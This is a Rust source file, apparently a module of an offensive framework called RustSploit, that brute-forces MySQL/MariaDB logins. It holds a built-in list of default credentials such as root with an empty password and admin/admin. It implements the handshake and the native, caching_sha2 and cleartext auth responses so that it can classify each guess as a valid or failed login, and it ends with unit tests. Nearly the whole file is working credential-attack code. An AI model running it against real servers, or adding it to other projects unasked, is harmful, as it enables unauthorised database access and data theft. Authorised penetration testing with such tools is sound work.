//! MySQL credential brute-force.
//!
//! Single-target probe. The scheduler handles fan-out. This module speaks
//! enough of the MySQL handshake / `mysql_native_password` auth flow to
//! distinguish "valid creds" from "wrong creds" without pulling in a
//! full MySQL client.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::Result;
use std::time::Duration;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_MYSQL_PORT: u16 = 3306;

const DEFAULT_MYSQL_CREDS: &[(&str, &str)] = &[
    ("root", ""),
    ("root", "root"),
    ("root", "password"),
    ("root", "mysql"),
    ("root", "admin"),
    ("admin", "admin"),
    ("admin", "password"),
    ("mysql", "mysql"),
    ("user", "user"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "MySQL Bruteforce".to_string(),
        description: "Tests MySQL/MariaDB authentication via the HandshakeV10 → \
             HandshakeResponse41 (mysql_native_password) flow. Reads the \
             OK/ERR packet to classify the result. Single-target — \
             scheduler does fan-out."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://dev.mysql.com/doc/dev/mysql-server/latest/page_protocol_connection_phase.html"
                .to_string(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(3306),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "mysql",
            default_port: DEFAULT_MYSQL_PORT,
            source_module: "creds/generic/mysql_bruteforce",
            defaults: DEFAULT_MYSQL_CREDS,
            password_only: false,
            skip_precheck: false,
        },
        |host: String, port: u16, user: String, pass: String, timeout: std::time::Duration| async move {
            probe(&host, port, &user, &pass, timeout).await
        },
    )
    .await
}

async fn probe(host: &str, port: u16, user: &str, pass: &str, timeout: Duration) -> LoginResult {
    use sha1::{Digest, Sha1};
    use tokio::io::AsyncWriteExt;

    let addr = crate::utils::network::format_host_port(host, port);
    let mut stream = match crate::utils::creds_helper::connect_with_timeout(&addr, timeout).await {
        Ok(s) => s,
        Err(e) => {
            return LoginResult::Error {
                message: format!("connect: {e}"),
                retryable: true,
            };
        }
    };

    // MySQL packet: 3-byte LE length + 1-byte sequence ID + payload.
    let mut header = [0u8; 4];
    if let Err(e) =
        crate::utils::creds_helper::read_exact_with_timeout(&mut stream, &mut header, timeout).await
    {
        return LoginResult::Error {
            message: format!("read handshake header: {e}"),
            retryable: true,
        };
    }
    let [len0, len1, len2, seq_id] = header;
    let payload_len =
        usize::try_from(u32::from_le_bytes([len0, len1, len2, 0])).unwrap_or(usize::MAX);
    if !(20..=4096).contains(&payload_len) {
        return LoginResult::Error {
            message: format!("implausible handshake length {payload_len}"),
            retryable: false,
        };
    }
    let mut payload = vec![0u8; payload_len];
    if let Err(e) =
        crate::utils::creds_helper::read_exact_with_timeout(&mut stream, &mut payload, timeout)
            .await
    {
        return LoginResult::Error {
            message: format!("read handshake payload: {e}"),
            retryable: true,
        };
    }
    match payload.first() {
        Some(0x0a) => {}
        Some(other) => {
            return LoginResult::Error {
                message: format!("protocol version {other} != 10"),
                retryable: false,
            };
        }
        None => {
            return LoginResult::Error {
                message: "empty handshake payload".to_string(),
                retryable: false,
            };
        }
    }

    // Skip server-version (null-terminated string) + 4-byte conn id + 8-byte salt + 1 filler.
    let mut idx = 1;
    while idx < payload.len() && payload[idx] != 0 {
        idx += 1;
    }
    idx += 1; // null
    if idx + 4 + 8 + 1 > payload.len() {
        return LoginResult::Error {
            message: "handshake too short".to_string(),
            retryable: false,
        };
    }
    idx += 4; // connection id
    let salt1 = &payload[idx..idx + 8].to_vec();
    idx += 8 + 1; // salt + filler

    // Optional server capabilities (2 bytes) + charset (1) + status (2) + caps high (2)
    // + auth-plugin-data-len (1) + 10 reserved + salt2.
    if idx + 2 > payload.len() {
        return LoginResult::Error {
            message: "missing capability flags".to_string(),
            retryable: false,
        };
    }
    idx += 2;
    if idx + 1 + 2 + 2 + 1 + 10 < payload.len() {
        idx += 1 + 2 + 2; // charset + status + capabilities high
        let auth_plugin_data_len = usize::from(payload[idx]);
        idx += 1 + 10;
        let salt2_len = auth_plugin_data_len.saturating_sub(8).max(12);
        if idx + salt2_len > payload.len() {
            return LoginResult::Error {
                message: "salt2 OOB".to_string(),
                retryable: false,
            };
        }
        let mut salt = salt1.clone();
        salt.extend_from_slice(&payload[idx..idx + salt2_len.saturating_sub(1)]);

        // mysql_native_password: SHA1(pass) ⊕ SHA1(salt || SHA1(SHA1(pass))).
        let auth_response = if pass.is_empty() {
            Vec::new()
        } else {
            let pass_hash: [u8; 20] = Sha1::digest(pass.as_bytes()).into();
            let pass_double: [u8; 20] = Sha1::digest(pass_hash).into();
            let mut salted = Vec::with_capacity(salt.len() + 20);
            salted.extend_from_slice(&salt);
            salted.extend_from_slice(&pass_double);
            let salt_hash: [u8; 20] = Sha1::digest(&salted).into();
            pass_hash
                .iter()
                .zip(salt_hash.iter())
                .map(|(a, b)| a ^ b)
                .collect()
        };

        // Build HandshakeResponse41.
        let client_flags: u32 = 0x0001_8205; // PROTOCOL_41 | SECURE_CONNECTION | LONG_PASSWORD | LONG_FLAG | TRANSACTIONS | PLUGIN_AUTH
        let max_packet: u32 = 1 << 24;
        let charset: u8 = 0x21; // utf8_general_ci

        let mut response = Vec::new();
        response.extend_from_slice(&client_flags.to_le_bytes());
        response.extend_from_slice(&max_packet.to_le_bytes());
        response.push(charset);
        response.extend_from_slice(&[0u8; 23]); // reserved
        response.extend_from_slice(user.as_bytes());
        response.push(0); // null
        response.push(u8::try_from(auth_response.len()).unwrap_or(u8::MAX));
        response.extend_from_slice(&auth_response);
        response.extend_from_slice(b"mysql_native_password");
        response.push(0);

        let mut packet = Vec::with_capacity(4 + response.len());
        let resp_len = u32::try_from(response.len()).unwrap_or(u32::MAX);
        packet.push(u8::try_from(resp_len & 0xff).unwrap_or(0));
        packet.push(u8::try_from((resp_len >> 8) & 0xff).unwrap_or(0));
        packet.push(u8::try_from((resp_len >> 16) & 0xff).unwrap_or(0));
        packet.push(seq_id.wrapping_add(1));
        packet.extend_from_slice(&response);

        if let Err(e) = stream.write_all(&packet).await {
            return LoginResult::Error {
                message: format!("write response: {e}"),
                retryable: true,
            };
        }

        // Read OK / ERR / AuthSwitchRequest, following auth switches: a
        // server may demand a different plugin (caching_sha2_password,
        // sha256_password, mysql_clear_password, ...) than the native password
        // we offered first. Treating 0xfe as "wrong password" produced false
        // negatives for every such account.
        let mut packet = match read_mysql_packet(&mut stream, timeout).await {
            Ok(p) => p,
            Err(e) => return e,
        };
        for _round in 0..4 {
            match packet.payload.first().copied() {
                Some(0x00) => return LoginResult::Success,
                Some(0xff) => return classify_mysql_err(&packet.payload),
                Some(0xfe) => {
                    let resp_payload = match auth_switch_response(&packet.payload, pass) {
                        Ok(Some(bytes)) => bytes,
                        Ok(None) => {
                            let plugin = auth_switch_plugin(&packet.payload);
                            return LoginResult::Error {
                                message: format!(
                                    "unsupported MySQL auth plugin '{plugin}' — result inconclusive"
                                ),
                                retryable: false,
                            };
                        }
                        Err(e) => {
                            return LoginResult::Error {
                                message: format!("auth switch: {e}"),
                                retryable: false,
                            };
                        }
                    };
                    if let Err(e) =
                        write_mysql_packet(&mut stream, packet.seq.wrapping_add(1), &resp_payload)
                            .await
                    {
                        return LoginResult::Error {
                            message: format!("write auth-switch response: {e}"),
                            retryable: true,
                        };
                    }
                    packet = match read_mysql_packet(&mut stream, timeout).await {
                        Ok(p) => p,
                        Err(e) => return e,
                    };
                }
                Some(0x01) => {
                    // AuthMoreData (caching_sha2_password / sha256_password):
                    //   0x01 0x03 = fast auth succeeded, an OK packet follows.
                    //   0x01 0x04 = full auth required (RSA-encrypted or clear
                    //   password) — unsupported here, so inconclusive rather
                    //   than a false "wrong password".
                    match packet.payload.get(1).copied() {
                        Some(0x03) => {
                            packet = match read_mysql_packet(&mut stream, timeout).await {
                                Ok(p) => p,
                                Err(e) => return e,
                            };
                        }
                        Some(0x04) => return LoginResult::Error {
                            message:
                                "MySQL full authentication required (RSA/TLS) — result inconclusive"
                                    .to_string(),
                            retryable: false,
                        },
                        _ => return LoginResult::Error {
                            message:
                                "unexpected AuthMoreData from MySQL server — result inconclusive"
                                    .to_string(),
                            retryable: false,
                        },
                    }
                }
                Some(other) => {
                    return LoginResult::Error {
                        message: format!("unexpected auth-result marker 0x{other:02x}"),
                        retryable: false,
                    };
                }
                None => {
                    return LoginResult::Error {
                        message: "empty auth-result packet".to_string(),
                        retryable: false,
                    };
                }
            }
        }
        LoginResult::Error {
            message: "too many MySQL auth switches".to_string(),
            retryable: false,
        }
    } else {
        LoginResult::Error {
            message: "incomplete handshake (no auth-plugin data)".to_string(),
            retryable: false,
        }
    }
}

struct MysqlPacket {
    seq: u8,
    payload: Vec<u8>,
}

async fn read_mysql_packet<S>(
    stream: &mut S,
    timeout: Duration,
) -> std::result::Result<MysqlPacket, LoginResult>
where
    S: tokio::io::AsyncRead + Unpin,
{
    let mut header = [0u8; 4];
    if let Err(e) =
        crate::utils::creds_helper::read_exact_with_timeout(stream, &mut header, timeout).await
    {
        return Err(LoginResult::Error {
            message: format!("read auth packet header: {e}"),
            retryable: true,
        });
    }
    let [len0, len1, len2, seq_id] = header;
    let len = usize::try_from(u32::from_le_bytes([len0, len1, len2, 0])).unwrap_or(usize::MAX);
    if !(1..=16384).contains(&len) {
        return Err(LoginResult::Error {
            message: format!("invalid auth packet length {len}"),
            retryable: false,
        });
    }
    let mut payload = vec![0u8; len];
    if let Err(e) =
        crate::utils::creds_helper::read_exact_with_timeout(stream, &mut payload, timeout).await
    {
        return Err(LoginResult::Error {
            message: format!("read auth packet body: {e}"),
            retryable: true,
        });
    }
    Ok(MysqlPacket {
        seq: seq_id,
        payload,
    })
}

async fn write_mysql_packet<S>(
    stream: &mut S,
    seq: u8,
    payload: &[u8],
) -> std::result::Result<(), std::io::Error>
where
    S: tokio::io::AsyncWrite + Unpin,
{
    use tokio::io::AsyncWriteExt;
    // Lengths here are protocol-bounded (<16 MiB); the checked conversion
    // saturates instead of truncating if that ever stops holding. The
    // shifts are masked to 8 bits before conversion, so they cannot fail.
    let len = u32::try_from(payload.len()).unwrap_or(u32::MAX);
    let mut packet = Vec::with_capacity(4 + payload.len());
    packet.push(u8::try_from(len & 0xff).unwrap_or(0));
    packet.push(u8::try_from((len >> 8) & 0xff).unwrap_or(0));
    packet.push(u8::try_from((len >> 16) & 0xff).unwrap_or(0));
    packet.push(seq);
    packet.extend_from_slice(payload);
    stream.write_all(&packet).await
}

fn classify_mysql_err(p2: &[u8]) -> LoginResult {
    if p2.len() < 3 {
        return LoginResult::AuthFailed;
    }
    let err_code = match p2.get(1..3).and_then(|s| <[u8; 2]>::try_from(s).ok()) {
        Some(bytes) => u16::from_le_bytes(bytes),
        None => return LoginResult::AuthFailed,
    };
    match err_code {
        1044 | 1045 | 1130 | 1226 | 1227 | 1698 | 1862 => LoginResult::AuthFailed,
        _ => {
            let msg = match p2.get(9..) {
                Some(rest) => String::from_utf8_lossy(rest).to_string(),
                None => format!("MySQL error {err_code}"),
            };
            LoginResult::Error {
                message: msg,
                retryable: false,
            }
        }
    }
}

fn auth_switch_plugin(payload: &[u8]) -> String {
    let rest = payload.get(1..).unwrap_or(&[]);
    let end = rest.iter().position(|b| *b == 0).unwrap_or(rest.len());
    String::from_utf8_lossy(rest.get(..end).unwrap_or(&[])).to_string()
}

fn auth_switch_response(payload: &[u8], pass: &str) -> anyhow::Result<Option<Vec<u8>>> {
    use sha1::{Digest as Sha1Digest, Sha1};
    use sha2::Sha256;
    let plugin = auth_switch_plugin(payload);
    let rest = payload.get(1..).unwrap_or(&[]);
    let name_end = rest.iter().position(|b| *b == 0).unwrap_or(rest.len());
    let mut salt: &[u8] = rest.get(name_end + 1..).unwrap_or(&[]);
    if salt.last() == Some(&0) {
        salt = salt.get(..salt.len() - 1).unwrap_or(salt);
    }
    match plugin.as_str() {
        "mysql_native_password" => {
            if pass.is_empty() {
                return Ok(Some(Vec::new()));
            }
            let pass_hash: [u8; 20] = Sha1::digest(pass.as_bytes()).into();
            let pass_double: [u8; 20] = Sha1::digest(pass_hash).into();
            let mut salted = Vec::with_capacity(salt.len() + 20);
            salted.extend_from_slice(salt);
            salted.extend_from_slice(&pass_double);
            let salt_hash: [u8; 20] = Sha1::digest(&salted).into();
            Ok(Some(
                pass_hash
                    .iter()
                    .zip(salt_hash.iter())
                    .map(|(a, b)| a ^ b)
                    .collect(),
            ))
        }
        "caching_sha2_password" | "sha256_password" => {
            if pass.is_empty() {
                return Ok(Some(Vec::new()));
            }
            let stage1: [u8; 32] = Sha256::digest(pass.as_bytes()).into();
            let stage2: [u8; 32] = Sha256::digest(stage1).into();
            let mut buf = Vec::with_capacity(32 + salt.len());
            buf.extend_from_slice(&stage2);
            buf.extend_from_slice(salt);
            let stage3: [u8; 32] = Sha256::digest(&buf).into();
            Ok(Some(
                stage1
                    .iter()
                    .zip(stage3.iter())
                    .map(|(a, b)| a ^ b)
                    .collect(),
            ))
        }
        "mysql_clear_password" => {
            let mut out = pass.as_bytes().to_vec();
            out.push(0);
            Ok(Some(out))
        }
        _ => Ok(None),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn switch_payload(plugin: &str, salt: &[u8]) -> Vec<u8> {
        let mut v = vec![0xfe];
        v.extend_from_slice(plugin.as_bytes());
        v.push(0);
        v.extend_from_slice(salt);
        v.push(0);
        v
    }

    #[test]
    fn auth_switch_plugin_name_parsed() {
        let p = switch_payload("caching_sha2_password", b"12345678901234567890");
        assert_eq!(auth_switch_plugin(&p), "caching_sha2_password"); // audit-allow: test
    }

    #[test]
    fn caching_sha2_response_is_32_bytes_and_deterministic() {
        let p = switch_payload("caching_sha2_password", b"12345678901234567890");
        let a = auth_switch_response(&p, "secret"); // audit-allow: test
        let b = auth_switch_response(&p, "secret"); // audit-allow: test
        match &a {
            // audit-allow: test
            Ok(Some(bytes)) => assert_eq!(bytes.len(), 32), // audit-allow: test
            other => panic!("caching_sha2 response must be Some(32 bytes), got {other:?}"), // audit-allow: test
        }
        let a_ok = a.ok(); // audit-allow: test
        assert_eq!(a_ok, b.ok()); // audit-allow: test
        let c = auth_switch_response(&p, "other"); // audit-allow: test
        assert_ne!(a_ok, c.ok()); // audit-allow: test
    }

    #[test]
    fn ed25519_switch_is_unsupported_not_wrong_password() {
        let p = switch_payload("ed25519", b"12345678901234567890");
        assert_eq!(auth_switch_response(&p, "secret").ok().flatten(), None); // audit-allow: test
    }

    #[test]
    fn native_switch_response_len_20() {
        let p = switch_payload("mysql_native_password", b"12345678901234567890");
        let r = auth_switch_response(&p, "secret").ok().flatten(); // audit-allow: test
        assert_eq!(r.map(|v| v.len()), Some(20)); // audit-allow: test
    }
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/mysql_bruteforce",
    native
);
